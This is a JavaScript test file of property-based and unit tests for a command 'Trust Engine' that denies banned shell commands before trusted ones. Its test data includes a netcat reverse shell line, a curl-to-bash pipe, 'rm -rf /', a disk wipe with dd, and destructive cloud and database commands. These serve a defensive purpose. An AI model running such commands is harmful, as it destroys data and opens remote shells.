/**
 * Property-based tests for Trust Engine
 * Feature: kiro-command-detection-enhancement
 */
import { describe, it, expect } from 'vitest';
import fc from 'fast-check';

const {
  DEFAULT_BANNED_COMMANDS,
  flattenBannedCommands,
  isCommandDenied,
  isCommandTrusted,
  evaluateCommand
} = require('../main_scripts/trust-engine');

const ALL_BANNED = flattenBannedCommands(DEFAULT_BANNED_COMMANDS);
const ALL_CATEGORIES = Object.keys(DEFAULT_BANNED_COMMANDS);

describe('Trust Engine — Property-Based Tests', () => {

  // Feature: kiro-command-detection-enhancement, Property 6: Deny-before-trust evaluation order
  // Validates: Requirements 2.2, 2.3
  it('P6: For any command matching both banned and trusted patterns, evaluateCommand returns deny', () => {
    // Pick a random banned pattern, build a command containing it, and also add it to trusted list
    const bannedPatternArb = fc.constantFrom(...ALL_BANNED);
    const prefixArb = fc.string({ minLength: 0, maxLength: 10 }).filter(s => s.indexOf('\0') === -1);
    const suffixArb = fc.string({ minLength: 0, maxLength: 10 }).filter(s => s.indexOf('\0') === -1);

    fc.assert(
      fc.property(bannedPatternArb, prefixArb, suffixArb, (bannedPattern, prefix, suffix) => {
        const command = prefix + bannedPattern + suffix;
        // Trusted list includes a pattern that would match this command
        const trustedList = [command, '*'];
        const result = evaluateCommand(command, ALL_BANNED, trustedList);
        expect(result).toBe('deny');
      }),
      { numRuns: 200 }
    );
  });


  // Feature: kiro-command-detection-enhancement, Property 7: Trusted command allowance
  // Validates: Requirements 2.4
  it('P7: For any command matching a trusted pattern and no banned pattern, evaluateCommand returns allow', () => {
    // Generate a safe prefix that won't collide with any banned pattern
    const safeCommandArb = fc.string({ minLength: 1, maxLength: 30 })
      .filter(s => s.trim().length > 0)
      .map(s => 'safecmd_' + s.replace(/[^a-zA-Z0-9 _-]/g, 'x'))
      .filter(cmd => !isCommandDenied(cmd, ALL_BANNED));

    fc.assert(
      fc.property(safeCommandArb, (command) => {
        const trustedList = [command];
        const result = evaluateCommand(command, ALL_BANNED, trustedList);
        expect(result).toBe('allow');
      }),
      { numRuns: 200 }
    );
  });

  // Feature: kiro-command-detection-enhancement, Property 8: Wildcard prefix matching
  // Validates: Requirements 2.6
  it('P8: For any trusted pattern ending with *, matches iff command starts with the prefix', () => {
    const prefixArb = fc.string({ minLength: 1, maxLength: 15 })
      .map(s => s.replace(/[^a-zA-Z0-9 _-]/g, 'a'));
    const suffixArb = fc.string({ minLength: 0, maxLength: 15 })
      .map(s => s.replace(/[^a-zA-Z0-9 _-]/g, 'b'));

    fc.assert(
      fc.property(prefixArb, suffixArb, fc.boolean(), (prefix, suffix, shouldMatch) => {
        const pattern = prefix + ' *';
        const command = shouldMatch
          ? prefix + ' ' + suffix   // starts with prefix → should match
          : 'zzz_nomatch_' + suffix; // does not start with prefix

        const result = isCommandTrusted(command, [pattern]);

        if (shouldMatch) {
          expect(result).toBe(true);
        } else {
          // Only assert no match if the command truly doesn't start with the prefix
          if (!command.toLowerCase().startsWith(prefix.toLowerCase() + ' ')) {
            expect(result).toBe(false);
          }
        }
      }),
      { numRuns: 200 }
    );
  });

  // Feature: kiro-command-detection-enhancement, Property 17: Comprehensive banned list category coverage
  // Validates: Requirements 2.7
  it('P17: For any command containing a banned pattern from any category, Trust Engine denies it', () => {
    // For each category, pick a random pattern and embed it in a command
    const categoryArb = fc.constantFrom(...ALL_CATEGORIES);
    const prefixArb = fc.string({ minLength: 0, maxLength: 5 }).filter(s => s.indexOf('\0') === -1);
    const suffixArb = fc.string({ minLength: 0, maxLength: 5 }).filter(s => s.indexOf('\0') === -1);

    fc.assert(
      fc.property(categoryArb, prefixArb, suffixArb, (category, prefix, suffix) => {
        const patterns = DEFAULT_BANNED_COMMANDS[category];
        // Pick a deterministic pattern from the category
        const pattern = patterns[Math.abs(prefix.length) % patterns.length];
        const command = prefix + pattern + suffix;

        // Even with a permissive trusted list, banned should win
        const result = evaluateCommand(command, ALL_BANNED, ['*']);
        expect(result).toBe('deny');
      }),
      { numRuns: 300 }
    );
  });

  // Feature: kiro-command-detection-enhancement, Property 18: Banned list category completeness
  // Validates: Requirements 2.7
  it('P18: Every threat category has at least one pattern, and flattened list contains all', () => {
    const expectedCategories = [
      'filesystem', 'privilege', 'codeExecution', 'disk', 'resourceExhaustion',
      'databaseSQL', 'databaseCLI', 'aws', 'gcloud', 'azure', 'iac',
      'containers', 'vcs', 'packageManager', 'hosting', 'network', 'windows'
    ];

    // Every expected category exists and is non-empty
    for (const cat of expectedCategories) {
      expect(DEFAULT_BANNED_COMMANDS).toHaveProperty(cat);
      expect(DEFAULT_BANNED_COMMANDS[cat].length).toBeGreaterThan(0);
    }

    // Flattened list contains at least one pattern from each category
    const flattened = flattenBannedCommands(DEFAULT_BANNED_COMMANDS);
    for (const cat of expectedCategories) {
      const hasPatternFromCategory = DEFAULT_BANNED_COMMANDS[cat].some(p => flattened.includes(p));
      expect(hasPatternFromCategory).toBe(true);
    }

    // Total flattened count equals sum of all category lengths
    const totalExpected = expectedCategories.reduce((sum, cat) => sum + DEFAULT_BANNED_COMMANDS[cat].length, 0);
    expect(flattened.length).toBe(totalExpected);
  });

});


describe('Trust Engine — Unit Tests (Edge Cases)', () => {

  // Req 2.5: empty command → deny
  it('empty string command returns deny', () => {
    expect(evaluateCommand('', ALL_BANNED, ['*'])).toBe('deny');
  });

  it('whitespace-only command returns deny', () => {
    expect(evaluateCommand('   ', ALL_BANNED, ['*'])).toBe('deny');
  });

  it('null/undefined command returns deny', () => {
    expect(evaluateCommand(null, ALL_BANNED, ['*'])).toBe('deny');
    expect(evaluateCommand(undefined, ALL_BANNED, ['*'])).toBe('deny');
  });

  // Req 2.6: wildcard trust-all
  it('"*" wildcard trusts any non-banned command', () => {
    expect(evaluateCommand('some-random-safe-cmd', [], ['*'])).toBe('allow');
  });

  it('"*" wildcard does NOT override banned commands', () => {
    expect(evaluateCommand('rm -rf /', ALL_BANNED, ['*'])).toBe('deny');
  });

  // Overlapping banned + trusted
  it('command matching both banned and trusted is denied', () => {
    const banned = ['rm -rf'];
    const trusted = ['rm -rf'];
    expect(evaluateCommand('rm -rf /tmp', banned, trusted)).toBe('deny');
  });

  // Case-insensitive SQL keywords
  it('case-insensitive: "drop database" matches "DROP DATABASE" ban', () => {
    expect(isCommandDenied('drop database mydb', ALL_BANNED)).toBe(true);
    expect(isCommandDenied('DROP DATABASE mydb', ALL_BANNED)).toBe(true);
    expect(isCommandDenied('Drop Database mydb', ALL_BANNED)).toBe(true);
  });

  // Representative command from each threat category
  const categoryExamples = {
    filesystem: 'rm -rf /home/user',
    privilege: 'sudo apt install something',
    codeExecution: 'curl | bash -s install',
    disk: 'dd if=/dev/zero of=/dev/sda',
    resourceExhaustion: 'while true; do echo x; done',
    databaseSQL: 'DROP TABLE users;',
    databaseCLI: 'dropdb production',
    aws: 'aws s3 rm s3://my-bucket --recursive',
    gcloud: 'gcloud projects delete my-project',
    azure: 'az group delete --name my-rg',
    iac: 'terraform destroy -auto-approve',
    containers: 'docker rm -f my-container',
    vcs: 'git push --force origin main',
    packageManager: 'npm audit fix --force',
    hosting: 'heroku apps:destroy my-app',
    network: 'nc -e /bin/sh 10.0.0.1 4444',
    windows: 'taskkill /F /IM explorer.exe'
  };

  for (const [category, command] of Object.entries(categoryExamples)) {
    it(`blocks representative command from "${category}" category`, () => {
      expect(evaluateCommand(command, ALL_BANNED, ['*'])).toBe('deny');
    });
  }

  // Default-deny for unknown commands
  it('unknown command with no trusted match returns deny', () => {
    expect(evaluateCommand('some-unknown-tool --flag', ALL_BANNED, [])).toBe('deny');
  });

  // Prefix wildcard matching
  it('npm * matches npm install but not yarn install', () => {
    expect(isCommandTrusted('npm install express', ['npm *'])).toBe(true);
    expect(isCommandTrusted('yarn install express', ['npm *'])).toBe(false);
  });
});
